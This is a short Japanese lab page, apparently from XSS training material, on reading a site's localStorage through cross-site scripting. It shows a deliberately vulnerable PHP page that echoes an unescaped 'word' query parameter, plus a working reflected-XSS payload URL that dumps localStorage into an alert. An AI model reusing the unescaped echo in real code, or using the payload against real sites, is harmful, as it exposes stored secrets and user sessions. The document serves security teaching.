## クロスサイトスクリプティング(XSS)攻撃 1

locatStorageの中身を取り出す

## 脆弱なソースコード (PHP)

```
<div class="box">locatStorageの中身を取り出す<br>
<form method="get" action="">search
<input name="word" type="text">
<input type="submit">
</form>
</div>
<script>
    localStorage.setItem('secret', '${secret}');
</script>
<?php
echo "<h1>".filter_input(INPUT_GET, 'word')."</h1>";
?>
```

## 攻撃方法

`xss-localstorage.php?word=<script>alert(JSON.stringify(localStorage))</script>`

